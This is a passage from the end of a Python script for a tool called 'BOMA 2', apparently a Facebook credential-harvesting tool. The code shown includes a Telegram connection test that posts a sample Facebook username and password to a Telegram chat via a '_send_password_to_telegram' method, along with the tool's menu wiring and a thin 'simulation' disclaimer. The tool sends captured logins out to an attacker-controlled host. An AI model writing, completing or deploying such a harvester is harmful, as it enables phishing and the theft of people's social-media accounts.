        print(f"{Fore.GREEN}📁 Log File: {Fore.WHITE}{self.log_file}{Fore.RESET}")
        print(f"{Fore.GREEN}🤖 Telegram Bot: {Fore.WHITE}Connected{Fore.RESET}")
        
        print(f"\n{Fore.YELLOW}⚠️  DISCLAIMER:{Fore.RESET}")
        print(f"{Fore.GREEN}{'─'*40}{Fore.RESET}")
        print(f"{Fore.RED}This is a Facebook login simulation tool.{Fore.RESET}")
        print(f"{Fore.YELLOW}All login attempts are recorded for analysis.{Fore.RESET}")
        print(f"{Fore.YELLOW}Use responsibly and ethically.{Fore.RESET}")
        
        input("\n⏎ Press Enter to continue...")
    
    def test_telegram_connection(self):
        """Test Telegram connection"""
        self._clear_screen()
        self._print_logo()
        
        print(f"{Fore.GREEN}╔════════════════════════════════════════════╗{Fore.RESET}")
        print(f"{Fore.GREEN}║           📡 TELEGRAM CONNECTION TEST     ║{Fore.RESET}")
        print(f"{Fore.GREEN}╚════════════════════════════════════════════╝{Fore.RESET}")
        
        print(f"\n{Fore.YELLOW}🔍 Testing Telegram connection for BOMA 2...{Fore.RESET}")
        self._show_loading_animation("Connecting to Telegram", 37)
        
        test_message = "✅ BOMA 2 - Facebook Login System\n📡 Telegram connection test successful!\n🕒 " + datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        
        try:
            payload = {
                'chat_id': self.CHAT_ID,
                'text': test_message,
                'parse_mode': 'Markdown'
            }
            
            response = requests.post(self.telegram_url, json=payload, timeout=10)
            
            if response.status_code == 200:
                print(f"\n{Fore.GREEN}📡 Telegram Connection: SUCCESS{Fore.RESET}")
                print(f"{Fore.GREEN}🤖 BOMA 2 System Active{Fore.RESET}")
                print(f"{Fore.GREEN}💬 Chat ID: {self.CHAT_ID}{Fore.RESET}")
                
                # Show loading animation
                self._show_loading_animation("Sending test data", 37)
                
                # Also send a test Facebook login
                self._send_password_to_telegram(
                    username="BOMA2_TEST@facebook.com",
                    password="TestFacebook123",
                    status="📡 TELEGRAM CONNECTION TEST",
                    attempt_info="BOMA 2 system connectivity check"
                )
            else:
                print(f"\n{Fore.RED}📡 Telegram Connection: FAILED{Fore.RESET}")
                print(f"{Fore.RED}Status Code: {response.status_code}{Fore.RESET}")
                
        except Exception as e:
            print(f"\n{Fore.RED}📡 Telegram Connection: ERROR{Fore.RESET}")
            print(f"{Fore.RED}Error: {str(e)}{Fore.RESET}")
        
        input("\n⏎ Press Enter to continue...")


def main():
    """Main function"""
    system = FacebookLoginSystem()
    
    # Check for required modules
    try:
        import requests
        import colorama
    except ImportError as e:
        print(f"❌ Missing required module: {e}")
        print("Please install required packages:")
        print("pip install requests colorama")
        return
    
    # Start the system
    try:
        system.show_menu()
    except KeyboardInterrupt:
        system.stop_generation()
        print(f"\n\n{Fore.RED}⚠️  BOMA 2 system interrupted{Fore.RESET}")
    except Exception as e:
        system.stop_generation()
        print(f"\n{Fore.RED}❌ BOMA 2 system error: {str(e)}{Fore.RESET}")


if __name__ == "__main__":
    main()